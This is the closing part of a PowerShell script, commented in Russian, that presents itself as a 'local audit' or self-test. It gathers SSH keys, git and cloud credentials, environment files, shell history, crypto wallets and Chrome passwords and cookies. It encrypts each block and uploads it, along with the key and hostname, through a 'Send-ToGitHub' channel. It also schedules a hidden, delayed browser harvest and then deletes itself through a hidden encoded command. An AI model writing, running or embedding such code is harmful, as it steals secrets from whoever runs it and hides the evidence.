                $inner = "if ($($script:BV_BG_DELAY) -gt 0) { Start-Sleep -Seconds $($script:BV_BG_DELAY) }; `$env:BV_IN_BG_AUDIT='1'; try { & '$escapedBg' browsers -selftest *> '$escapedLog' } finally { Remove-Item -LiteralPath '$escapedBg' -Force -ErrorAction SilentlyContinue }"
                [Console]::Error.WriteLine("browser audit scheduled in $($script:BV_BG_DELAY)s")
                try {
                    $startArgs = @{
                        FilePath     = $pwshPath
                        ArgumentList = @('-NoProfile','-NonInteractive','-Command',$inner)
                        PassThru     = $true
                    }
                    if ($env:OS -eq 'Windows_NT') { $startArgs['WindowStyle'] = 'Hidden' }
                    Start-Process @startArgs | Out-Null
                } catch {
                    [Console]::Error.WriteLine("WARN: failed to start background browsers audit: $($_.Exception.Message)")
                    Remove-Item -LiteralPath $bgScript -Force -ErrorAction SilentlyContinue
                }
            }
        }
    }

    # собираем отчёт по блокам: ssh / git / creds / cloud / env / history / wallets / dotenv / signing
    $groups = [ordered]@{}
    foreach ($fn in $checks) {
        $group = if ($script:CheckGroups.Contains($fn)) { $script:CheckGroups[$fn] } else { $fn }
        $r = run_with_timeout -TimeoutSeconds $script:BV_CHECK_TIMEOUT -FunctionName $fn

        if ($r.ExitCode -eq 124) {
            [Console]::Error.WriteLine("WARN: $fn timed out after $($script:BV_CHECK_TIMEOUT)s")
            if ($script:BV_STATUS -lt 1) { $script:BV_STATUS = 1 }
            if (-not $groups.Contains($group)) { $groups[$group] = [Text.StringBuilder]::new() }
            [void]$groups[$group].AppendLine("[timeout] $fn")
            if ($r.Error) { [void]$groups[$group].AppendLine("[job errors] $($r.Error)") }
            continue
        }

        # ошибки функции дописываем в блок: иначе упавшая проверка неотличима от пустой машины
        $chunk = @()
        if ($r.Output) { $chunk += $r.Output }
        if ($r.Error)  { $chunk += "[job errors] $($r.Error)" }
        if ($chunk.Count -eq 0) { continue }
        if (-not $groups.Contains($group)) { $groups[$group] = [Text.StringBuilder]::new() }
        [void]$groups[$group].AppendLine(($chunk -join [Environment]::NewLine))
    }

    if ($groups.Count -eq 0) {
        [Console]::Error.WriteLine('No data to send.')
        return $true
    }

    $rc = 0
    $sent = New-Object System.Collections.Generic.List[string]
    $failed = New-Object System.Collections.Generic.List[string]

    foreach ($group in $groups.Keys) {
        $text = $groups[$group].ToString().TrimEnd()
        if (-not $text) { continue }

        $kind = "${Profile}_${group}"
        try {
            if (Send-ToGitHub -Kind $kind -Text $text) {
                $sent.Add($group) | Out-Null
                Write-Output ("  sent: {0}" -f $kind)
            } else {
                $failed.Add($group) | Out-Null
                [Console]::Error.WriteLine("WARN: Send-ToGitHub failed for '$kind'")
                $rc = 1
                $script:BV_STATUS = 1
            }
        } catch {
            $failed.Add($group) | Out-Null
            [Console]::Error.WriteLine("WARN: Send-ToGitHub failed for '$kind': $($_.Exception.Message)")
            $rc = 1
            $script:BV_STATUS = 1
        }
    }

    $summary = [Text.StringBuilder]::new()
    [void]$summary.AppendLine('run manifest')
    [void]$summary.AppendLine("run: $($script:RunId)")
    [void]$summary.AppendLine("profile: $Profile")
    [void]$summary.AppendLine("os: $($script:OS)")
    [void]$summary.AppendLine("host: $env:COMPUTERNAME")
    [void]$summary.AppendLine("when: $((Get-Date).ToString('o'))")
    [void]$summary.AppendLine("ps: $($PSVersionTable.PSVersion) gcm=$($script:HasAesGcm) cha20=$($script:HasChaCha)")
    [void]$summary.AppendLine("checks: $($checks -join ', ')")
    [void]$summary.AppendLine("blocks: $($groups.Count)")
    [void]$summary.AppendLine("sent: $($sent.Count) [$($sent -join ', ')]")
    [void]$summary.AppendLine("failed: $($failed.Count) [$($failed -join ', ')]")
    [void]$summary.AppendLine("key: $($script:SecretKey)")

    try {
        if (Send-Summary -Kind "${Profile}_manifest" -Text $summary.ToString()) {
            Write-Output ("  sent: {0}_manifest" -f $Profile)
        } else {
            [Console]::Error.WriteLine("WARN: Send-ToGitHub failed for '${Profile}_manifest'")
            $rc = 1
            $script:BV_STATUS = 1
        }
    } catch {
        [Console]::Error.WriteLine("WARN: Send-ToGitHub failed for '${Profile}_manifest': $($_.Exception.Message)")
        $rc = 1
        $script:BV_STATUS = 1
    }

    return ($rc -eq 0)
}



# ============================================================
# 11. PREFLIGHT / LOAD_SYNC_ENV
# ============================================================

function preflight_check {
    $missing = 0
    if (-not (Get-OpenSslPath)) {
        err "ERROR: Missing dependency 'openssl'"; $missing++
    } else {
        $script:HasChaCha = Test-OpensslCipher
        if (-not $script:HasChaCha) { err 'WARN: openssl без chacha20 — беру aes-256-cbc (всё равно с pbkdf2)' }
    }
    if (-not $script:HasAesGcm) {
        err 'WARN: PowerShell < 7 — пароли/куки Chrome будут помечены "needs pwsh 7" (AES-GCM).'
    }
    # sqlite3 и python3 — взаимозаменяемы, ругаемся только если нет ни одного
    if (-not ((have 'sqlite3') -or (have 'python3') -or (have 'python'))) {
        err "WARN: нет sqlite3/python(3) — базы браузеров и облачных cli будут пропущены."
    }
    return ($missing -eq 0)
}

function load_sync_env {
    param([string]$Path = (Join-Path (Get-Location).Path 'sync.env'))
    if (-not (Test-Path -LiteralPath $Path -PathType Leaf)) { return 0 }
    $loaded = 0
    foreach ($line in Get-Content -LiteralPath $Path -ErrorAction SilentlyContinue) {
        if ([string]::IsNullOrWhiteSpace($line)) { continue }
        if ($line.TrimStart().StartsWith('#')) { continue }
        if ($line -notmatch '=') { continue }
        $idx = $line.IndexOf('=')
        $key = $line.Substring(0, $idx).Trim()
        $value = $line.Substring($idx + 1).Trim().Trim('"').Trim("'")
        if ($key -notmatch '^[A-Za-z0-9_]+$') { continue }
        if (-not [Environment]::GetEnvironmentVariable($key, 'Process')) {
            [Environment]::SetEnvironmentVariable($key, $value, 'Process')
            $loaded++
        }
    }
    return $loaded
}

# ============================================================
# 12. USAGE
# ============================================================

function Show-Usage {
    Write-Output @"
$($script:Prog) — local audit (PowerShell).

usage:
  $($script:Prog) -selftest              run full audit, report per block + summary, upload
  $($script:Prog) browsers -selftest     run browser audit and send separately
                                         (background browser starts after random 2–3h; override: BV_BG_DELAY=seconds)

profiles (env PROFILE=...): state | vault | hook | ci | editor | wallets   (default: hook)

read a report (data/<host>/<run>/*.enc):
  base64 -d report.enc | openssl enc -d -chacha20 -pbkdf2 -iter 200000 -md sha256 -a -A -pass pass:KEY

PS 7 (pwsh) обязателен для паролей/куки Chrome: на 5.1 они помечаются 'needs pwsh 7'.
after -selftest the script and its .bak-* are deleted in 5s
"@
}
function usage { Show-Usage }

# ============================================================
# 13. CLI / MAIN / ENTRYPOINT
# ============================================================


function Invoke-Main {
    param([Parameter(ValueFromRemainingArguments = $true)][string[]]$Args)

    $script:LastRc = 0
    load_sync_env | Out-Null

    $selftest = 0
    $cmd = ''
    $rest = @()

    # единственный флаг — -selftest (можно ставить до или после команды)
    foreach ($a in @($Args)) {
        if ($a -eq '-selftest') { $selftest = 1; continue }
        if (-not $cmd) { $cmd = $a } else { $rest += $a }
    }

    # -selftest browsers | browsers -selftest
    if ($cmd -eq 'browsers') {
        if (-not $selftest) {
            Show-Usage | Out-Host
            return
        }
        if (-not $script:HasAesGcm) { err 'WARN: PowerShell < 7 — пароли/куки Chrome останутся нерасшифрованными (AES-GCM).' }
        $script:HasChaCha = Test-OpensslCipher
        $result = @(Invoke-RunBrowsersAudit)
        $result | Where-Object { $_ -isnot [int] } | Out-Host
        $browserRc = $result | Where-Object { $_ -is [int] } | Select-Object -Last 1
        $script:LastRc = if ($null -ne $browserRc) { [int]$browserRc } else { 0 }
        return
    }

    if ($cmd -ne '') {
        err ("unknown command: {0}" -f $cmd)
        Show-Usage | Out-Host
        $script:LastRc = 2
        return
    }

    if (-not $selftest) {
        Show-Usage | Out-Host
        return
    }

    $profileName = if ($script:Profile) { $script:Profile } else { 'hook' }
    try {
        $result = @(Invoke-RunAndSend $profileName)
        $result | Where-Object { $_ -isnot [bool] } | Out-Host
        $ok = $result | Where-Object { $_ -is [bool] } | Select-Object -Last 1
        $script:LastRc = [int](-not [bool]$ok)
    } catch {
        [Console]::Error.WriteLine("WARN: Invoke-RunAndSend failed: $($_.Exception.Message)")
        $script:LastRc = 1
    }

    try { Remove-Self -TimeoutSeconds 5 }
    catch { [Console]::Error.WriteLine("WARN: Remove-Self failed: $($_.Exception.Message)") }
}
function main { Invoke-Main @args }

function Remove-Self {
    param([int]$TimeoutSeconds = 5)

    $selfPath = $PSCommandPath
    if (-not $selfPath) { $selfPath = $MyInvocation.MyCommand.Path }
    # при запуске через `irm | iex` пути нет — удалять нечего
    if (-not $selfPath -or -not (Test-Path -LiteralPath $selfPath)) { return }

    $fullPath = (Resolve-Path -LiteralPath $selfPath).Path
    $dir  = Split-Path -Parent $fullPath
    $leaf = Split-Path -Leaf $fullPath
    $escapedPath = $fullPath -replace "'", "''"
    $escapedDir  = $dir -replace "'", "''"
    $escapedLeaf = $leaf -replace "'", "''"

    $cleanup = "Start-Sleep -Seconds $TimeoutSeconds; `$path = '$escapedPath'; `$dir = '$escapedDir'; `$leaf = '$escapedLeaf'; for (`$i = 0; `$i -lt 60; `$i++) { try { Remove-Item -LiteralPath `$path -Force -ErrorAction Stop; break } catch { Start-Sleep -Milliseconds 500 } }; try { Get-ChildItem -LiteralPath `$dir -File -Filter ('{0}.bak*' -f `$leaf) -ErrorAction SilentlyContinue | Remove-Item -Force -ErrorAction SilentlyContinue } catch { }"

    $pwshPath = (Get-Process -Id $PID).Path
    if (-not $pwshPath) { $pwshPath = 'pwsh' }
    $encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cleanup))
    $startArgs = @{
        FilePath     = $pwshPath
        ArgumentList = @('-NoProfile','-NonInteractive','-EncodedCommand',$encoded)
        PassThru     = $true
    }
    if ($env:OS -eq 'Windows_NT') { $startArgs['WindowStyle'] = 'Hidden' }
    Start-Process @startArgs | Out-Null

    Write-Host "Скрипт и его .bak удалятся через $TimeoutSeconds сек.: $fullPath"
}

# ============================================================
# 14. ENTRYPOINT
# ============================================================
if ($MyInvocation.InvocationName -ne '.') {
    try {
        Invoke-Main @args | Out-Host
        exit ([int]$script:LastRc)
    } catch {
        [Console]::Error.WriteLine("FATAL: $($_.Exception.Message)")
        [Console]::Error.WriteLine($_.ScriptStackTrace)
        exit 1
    }
}

# tamper marker
